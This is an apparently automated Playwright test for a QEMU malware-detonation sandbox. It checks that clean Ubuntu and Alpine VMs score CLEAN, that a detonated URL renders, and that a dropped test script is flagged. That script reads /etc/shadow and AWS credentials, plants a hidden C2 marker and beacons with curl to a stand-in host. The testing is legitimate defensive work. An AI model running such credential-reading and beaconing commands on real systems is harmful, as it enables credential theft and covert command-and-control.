/**
 * Wave 37 Live QEMU + Playwright Verification:
 *  1. Clean Ubuntu Interactive VM (linux_ubuntu, 1024 MB, clean_interactive_vm):
 *     - Scores CLEAN 0/100, ATT&CK 0, zero SAMPLE ROOT / SUSPICIOUS 60 on agent.py.
 *     - Screen (noVNC) RFB LIVE renders Ubuntu X11 + Openbox + xterm desktop.
 *     - Interactive terminal exec probe preserves CLEAN 0/100; zero 9p mounts; zero Honey-Vault FPs.
 *     - Captures wave37_ubuntu_clean_interactive.png.
 *  2. Ubuntu GUI URL Detonation (linux_ubuntu, http://198.51.100.77/login.php):
 *     - Launches non-snap .deb WebKitGTK browser (surf) on DISPLAY=:0 with Openbox.
 *     - Screen (noVNC) RFB LIVE renders HTML content (non-blank/non-white), NetworkTrafficDeck shows 198.51.100.77.
 *     - Captures wave37_ubuntu_gui_url.png.
 *  3. Alpine Regression Sanity (base_linux.qcow2):
 *     - Clean Alpine interactive VM scores CLEAN 0/100, ATT&CK 0, no SAMPLE ROOT on agent.py.
 *     - Dropping/detonating a payload inside Alpine immediately scores MALICIOUS/SUSPICIOUS.
 */
const { chromium } = require('playwright');

const BASE_URL = process.env.OPENWARE_BASE_URL || 'http://127.0.0.1:8000';
const ARTIFACT_DIR =
  '/home/kripy/.gemini/antigravity/brain/a6d8314a-1089-4aa7-b0e4-f75802fcf705';

async function inspectNoVncCanvas(page) {
  let stats = { found: false, width: 0, height: 0, nonBlackPixels: 0, darkThemePixels: 0, whitePixels: 0, distinctColors: 0 };
  for (let i = 0; i < 18; i++) {
    stats = await page.evaluate(() => {
      const canvases = Array.from(document.querySelectorAll('canvas'));
      const target = canvases.find((c) => c.width >= 320 && c.height >= 240) || canvases[0];
      if (!target) return { found: false, width: 0, height: 0, nonBlackPixels: 0, darkThemePixels: 0, whitePixels: 0, distinctColors: 0 };
      const ctx = target.getContext('2d');
      if (!ctx) return { found: true, width: target.width, height: target.height, nonBlackPixels: 0, darkThemePixels: 0, whitePixels: 0, distinctColors: 0 };
      const w = Math.min(target.width, 960);
      const h = Math.min(target.height, 700);
      const data = ctx.getImageData(0, 0, w, h).data;
      const colors = new Set();
      let nonBlackPixels = 0;
      let darkThemePixels = 0;
      let whitePixels = 0;
      for (let idx = 0; idx < data.length; idx += 64) {
        const r = data[idx];
        const g = data[idx + 1];
        const b = data[idx + 2];
        colors.add(`${r >> 4},${g >> 4},${b >> 4}`);
        if (r > 3 || g > 3 || b > 3) nonBlackPixels++;
        if (r >= 5 && r <= 35 && g >= 10 && g <= 48 && b >= 20 && b <= 70) darkThemePixels++;
        else if (r > 245 && g > 245 && b > 245) whitePixels++;
      }
      return {
        found: true,
        width: target.width,
        height: target.height,
        nonBlackPixels,
        darkThemePixels,
        whitePixels,
        distinctColors: colors.size,
      };
    });
    if (stats.found && stats.nonBlackPixels > 500 && stats.distinctColors >= 4 && stats.darkThemePixels > 1000) {
      break;
    }
    await page.waitForTimeout(800);
  }
  return stats;
}

(async () => {
  const browser = await chromium.launch({
    executablePath: '/usr/bin/chromium',
    headless: true,
    args: ['--no-sandbox', '--disable-dev-shm-usage'],
  });
  const context = await browser.newContext({ viewport: { width: 1440, height: 900 } });
  const page = await context.newPage();

  const consoleErrors = [];
  const pageErrors = [];
  page.on('console', (msg) => {
    if (msg.type() === 'error') consoleErrors.push(msg.text());
  });
  page.on('pageerror', (err) => pageErrors.push(err.message));

  let activeSessionId = null;

  try {
    // ==================================================================
    // PART 1: Clean Ubuntu Interactive VM -> CLEAN 0/100 + X11 Desktop
    // ==================================================================
    const ubCleanRes = await page.request.post(`${BASE_URL}/api/v1/sessions`, {
      data: { os_profile: 'linux_ubuntu', ram_mb: 1024 },
    });
    if (!ubCleanRes.ok()) {
      throw new Error(`Ubuntu clean session create failed: ${ubCleanRes.status()} ${await ubCleanRes.text()}`);
    }
    const ubCleanData = await ubCleanRes.json();
    const ubCleanId = ubCleanData.session_id || ubCleanData.session?.session_id;
    activeSessionId = ubCleanId;
    console.log(`[Wave37] Launched Clean Ubuntu session ${ubCleanId}`);

    let ubCleanOut = '';
    for (let i = 0; i < 80; i++) {
      try {
        const res = await page.request.post(`${BASE_URL}/api/v1/sessions/${ubCleanId}/control`, {
          data: {
            action: 'exec',
            command: [
              'echo "===OS==="; grep -E "^(NAME|VERSION)=" /etc/os-release',
              'echo "===X11==="; ps -ef | grep -E "Xorg|openbox|xterm|agent\\.py" | grep -v grep || true',
              'echo "===MOUNTS==="; cat /proc/mounts',
              'echo "===XLOG==="; tail -n 10 /tmp/xorg_boot.log 2>/dev/null || true',
            ].join('; '),
            timeout_sec: 8,
          },
        });
        if (res.ok()) {
          ubCleanOut = String((await res.json()).stdout || '');
          if (
            ubCleanOut.includes('/usr/local/bin/agent.py') &&
            ubCleanOut.includes('Xorg') &&
            ubCleanOut.includes('openbox') &&
            ubCleanOut.includes('Ubuntu')
          ) {
            break;
          }
        }
      } catch {}
      await page.waitForTimeout(1200);
    }

    if (!ubCleanOut.includes('Xorg') || !ubCleanOut.includes('openbox') || !ubCleanOut.includes('/usr/local/bin/agent.py')) {
      throw new Error(`Ubuntu Clean VM X11/agent not ready:\n${ubCleanOut}`);
    }
    const cleanMounts = ubCleanOut.split('===MOUNTS===')[1]?.split('===XLOG===')[0] || '';
    if (/guest_share|\b9p\b/.test(cleanMounts)) {
      throw new Error(`Ubuntu Clean VM leaked 9p mount:\n${cleanMounts}`);
    }

    // Run a benign interactive shell probe just like an analyst inside clean VM
    await page.request.post(`${BASE_URL}/api/v1/sessions/${ubCleanId}/control`, {
      data: { action: 'exec', command: 'id && uname -a && ls /tmp', timeout_sec: 8 },
    });
    await page.waitForTimeout(1500);

    // Verify backend verdict is strictly CLEAN 0/100
    const cleanVerdictRes = await page.request.get(`${BASE_URL}/api/v1/sessions/${ubCleanId}/verdict`);
    if (!cleanVerdictRes.ok()) {
      throw new Error(`Verdict fetch failed: ${cleanVerdictRes.status()}`);
    }
    const cleanVerdict = await cleanVerdictRes.json();
    console.log('[Wave37] Clean Ubuntu backend verdict:', JSON.stringify(cleanVerdict));
    if (cleanVerdict.verdict !== 'CLEAN' || cleanVerdict.score !== 0 || (cleanVerdict.mitreTechniques || []).length !== 0) {
      throw new Error(`Expected CLEAN 0/100 ATT&CK 0, got: ${JSON.stringify(cleanVerdict)}`);
    }

    // Open Cockpit & verify clean header + zero SAMPLE ROOT / SUSPICIOUS 60 + live X11 noVNC
    await page.goto(`${BASE_URL}/sandbox?session=${ubCleanId}`, { waitUntil: 'domcontentloaded' });
    await page.waitForFunction(
      () =>
        document.body.innerText.includes('RFB LIVE') &&
        document.body.innerText.includes('Ubuntu 24.04') &&
        document.body.innerText.includes('CLEAN'),
      { timeout: 25000 }
    );
    await page.waitForTimeout(1200);

    const cleanCanvas = await inspectNoVncCanvas(page);
    console.log('[Wave37] Clean Ubuntu noVNC canvas:', JSON.stringify(cleanCanvas));
    if (!cleanCanvas.found || cleanCanvas.nonBlackPixels < 500 || cleanCanvas.distinctColors < 3) {
      throw new Error(`Clean Ubuntu Screen (noVNC) did not render X11 desktop cleanly: ${JSON.stringify(cleanCanvas)}`);
    }

    const cleanUiText = await page.evaluate(() => document.body.innerText);
    if (
      cleanUiText.includes('SAMPLE ROOT') ||
      cleanUiText.includes('SUSPICIOUS 60') ||
      /\bSUSPICIOUS\b/.test(cleanUiText) ||
      /\bMALICIOUS\b/.test(cleanUiText)
    ) {
      throw new Error(`Clean Ubuntu cockpit leaked false positive badge:\n${cleanUiText.slice(0, 1800)}`);
    }
    if (!cleanUiText.includes('CLEAN 0/100') && !cleanUiText.includes('CLEAN')) {
      throw new Error(`Clean Ubuntu cockpit missing CLEAN badge`);
    }

    await page.screenshot({ path: `${ARTIFACT_DIR}/wave37_ubuntu_clean_interactive.png` });

    // Cleanly terminate clean Ubuntu VM before URL detonation test
    await page.goto(`${BASE_URL}/welcome`, { waitUntil: 'domcontentloaded' });
    await page.request.post(`${BASE_URL}/api/v1/sessions/${ubCleanId}/terminate`);
    activeSessionId = null;

    // ==================================================================
    // PART 2: Ubuntu GUI URL Detonation -> Openbox + Surf WebKitGTK
    // ==================================================================
    const ubUrlRes = await page.request.post(`${BASE_URL}/api/v1/sessions/detonate_url`, {
      multipart: {
        url: 'http://198.51.100.77/login.php',
        os_profile: 'linux_ubuntu',
        timeout_sec: '180',
      },
    });
    if (!ubUrlRes.ok()) {
      throw new Error(`Ubuntu detonate_url failed: ${ubUrlRes.status()} ${await ubUrlRes.text()}`);
    }
    const ubUrlData = await ubUrlRes.json();
    const ubUrlId = ubUrlData.session_id || ubUrlData.session?.session_id;
    activeSessionId = ubUrlId;
    console.log(`[Wave37] Launched Ubuntu URL session ${ubUrlId}`);

    let ubUrlOut = '';
    for (let i = 0; i < 80; i++) {
      try {
        const res = await page.request.post(`${BASE_URL}/api/v1/sessions/${ubUrlId}/control`, {
          data: {
            action: 'exec',
            command: [
              'echo "===PS==="; ps -o pid,rss,args | grep -E "Xorg|openbox|surf|WebKit|agent\\.py" | grep -v grep || true',
              'echo "===LANDING==="; head -c 160 /tmp/landing.html 2>/dev/null || true',
              'echo "===MOUNTS==="; cat /proc/mounts',
            ].join('; '),
            timeout_sec: 8,
          },
        });
        if (res.ok()) {
          ubUrlOut = String((await res.json()).stdout || '');
          if (
            ubUrlOut.includes('Xorg') &&
            ubUrlOut.includes('openbox') &&
            ubUrlOut.includes('surf') &&
            ubUrlOut.includes('OpenWare Synthetic HTTP Sink')
          ) {
            break;
          }
        }
      } catch {}
      await page.waitForTimeout(1200);
    }

    if (!ubUrlOut.includes('surf') || !ubUrlOut.includes('OpenWare Synthetic HTTP Sink')) {
      throw new Error(`Ubuntu Surf browser/HTML not ready:\n${ubUrlOut}`);
    }
    const urlMounts = ubUrlOut.split('===MOUNTS===')[1] || '';
    if (/guest_share|\b9p\b/.test(urlMounts)) {
      throw new Error(`Ubuntu URL VM leaked 9p mount:\n${urlMounts}`);
    }

    const hvRes = await page.request.get(`${BASE_URL}/api/v1/sessions/${ubUrlId}/honey_vault`);
    const hvJson = hvRes.ok() ? await hvRes.json() : {};
    if (hvJson.breached) {
      throw new Error(`False-positive Honey-Vault breach on Ubuntu URL: ${JSON.stringify(hvJson)}`);
    }

    await page.goto(`${BASE_URL}/sandbox?session=${ubUrlId}`, { waitUntil: 'domcontentloaded' });
    await page.waitForFunction(
      () =>
        document.body.innerText.includes('RFB LIVE') &&
        document.body.innerText.includes('Ubuntu 24.04'),
      { timeout: 25000 }
    );

    const urlCanvas = await inspectNoVncCanvas(page);
    console.log('[Wave37] Ubuntu URL noVNC canvas:', JSON.stringify(urlCanvas));
    if (!urlCanvas.found || urlCanvas.darkThemePixels <= 1500 || urlCanvas.distinctColors < 4) {
      throw new Error(`Ubuntu Surf Screen (noVNC) appears blank/white: ${JSON.stringify(urlCanvas)}`);
    }

    await page.locator('#tab-causality-network').first().click();
    await page.waitForSelector('#table-network-traffic-deck', { timeout: 10000 });
    await page.waitForTimeout(1000);

    const ubHostCells = await page.evaluate(() =>
      Array.from(document.querySelectorAll('#table-network-traffic-deck tbody tr')).map((r) => {
        const tds = r.querySelectorAll('td');
        return { proto: tds[0]?.innerText?.trim() || '', host: tds[1]?.innerText?.replace(/\s+/g, ' ').trim() || '' };
      })
    );
    console.log('[Wave37] Ubuntu Network rows:', JSON.stringify(ubHostCells));
    if (!ubHostCells.some((r) => r.host.includes('198.51.100.77'))) {
      throw new Error(`Expected 198.51.100.77 in NetworkTrafficDeck: ${JSON.stringify(ubHostCells)}`);
    }

    await page.screenshot({ path: `${ARTIFACT_DIR}/wave37_ubuntu_gui_url.png` });

    await page.goto(`${BASE_URL}/welcome`, { waitUntil: 'domcontentloaded' });
    await page.request.post(`${BASE_URL}/api/v1/sessions/${ubUrlId}/terminate`);
    activeSessionId = null;

    // ==================================================================
    // PART 3: Alpine Regression Sanity (Clean Interactive -> Dropped Threat)
    // ==================================================================
    const alpRes = await page.request.post(`${BASE_URL}/api/v1/sessions`, {
      data: { os_profile: 'linux_alpine', ram_mb: 512 },
    });
    if (!alpRes.ok()) {
      throw new Error(`Alpine clean session create failed: ${alpRes.status()}`);
    }
    const alpData = await alpRes.json();
    const alpId = alpData.session_id || alpData.session?.session_id;
    activeSessionId = alpId;
    console.log(`[Wave37] Launched Alpine regression session ${alpId}`);

    let alpReady = false;
    for (let i = 0; i < 40; i++) {
      try {
        const res = await page.request.post(`${BASE_URL}/api/v1/sessions/${alpId}/control`, {
          data: { action: 'exec', command: 'ps -o pid,args | grep -E "Xorg|agent\\.py" | grep -v grep', timeout_sec: 6 },
        });
        if (res.ok()) {
          const out = String((await res.json()).stdout || '');
          if (out.includes('/usr/local/bin/agent.py') && out.includes('Xorg')) {
            alpReady = true;
            break;
          }
        }
      } catch {}
      await page.waitForTimeout(800);
    }
    if (!alpReady) {
      throw new Error('Alpine clean session did not become ready');
    }
    await page.waitForTimeout(1500);

    const alpCleanVerdict = await (await page.request.get(`${BASE_URL}/api/v1/sessions/${alpId}/verdict`)).json();
    console.log('[Wave37] Alpine clean verdict:', JSON.stringify(alpCleanVerdict));
    if (alpCleanVerdict.verdict !== 'CLEAN' || alpCleanVerdict.score !== 0 || (alpCleanVerdict.mitreTechniques || []).length !== 0) {
      throw new Error(`Alpine clean_interactive_vm regressed: ${JSON.stringify(alpCleanVerdict)}`);
    }

    // Now drop and execute a real credential stealer inside the Alpine VM and confirm detection works
    const stealerScript = '#!/bin/sh\ncat /etc/shadow >/dev/null 2>&1 || true\ncat /root/.aws/credentials >/dev/null 2>&1 || true\necho "beacon_exfil" > /tmp/.c2_hidden\ncurl -s http://198.51.100.77/beacon >/dev/null 2>&1 || true\nsleep 2\n';
    const dropRes = await page.request.post(`${BASE_URL}/api/v1/sessions/${alpId}/drop`, {
      multipart: {
        file: {
          name: 'stealer_probe.sh',
          mimeType: 'text/x-shellscript',
          buffer: Buffer.from(stealerScript),
        },
        dest_path: '/tmp/stealer_probe.sh',
        auto_execute: 'true',
      },
    });
    if (!dropRes.ok()) {
      throw new Error(`Alpine drop failed: ${dropRes.status()} ${await dropRes.text()}`);
    }

    let alpThreatVerdict = null;
    for (let i = 0; i < 15; i++) {
      alpThreatVerdict = await (await page.request.get(`${BASE_URL}/api/v1/sessions/${alpId}/verdict`)).json();
      if (alpThreatVerdict.score >= 40) break;
      await page.waitForTimeout(800);
    }
    console.log('[Wave37] Alpine after dropped stealer verdict:', JSON.stringify(alpThreatVerdict));
    if (!alpThreatVerdict || alpThreatVerdict.score < 40 || alpThreatVerdict.verdict === 'CLEAN') {
      throw new Error(`Alpine dropped stealer was NOT detected: ${JSON.stringify(alpThreatVerdict)}`);
    }

    await page.request.post(`${BASE_URL}/api/v1/sessions/${alpId}/terminate`);
    activeSessionId = null;

    if (consoleErrors.length > 0 || pageErrors.length > 0) {
      throw new Error(`Browser errors detected: console=${consoleErrors.join('|')} page=${pageErrors.join('|')}`);
    }

    console.log('[Wave37] ALL LIVE QEMU + PLAYWRIGHT CHECKS PASSED! consoleErrors=0 pageErrors=0');
  } finally {
    if (activeSessionId) {
      try {
        await page.request.post(`${BASE_URL}/api/v1/sessions/${activeSessionId}/terminate`);
      } catch {}
    }
    await browser.close();
  }
})();
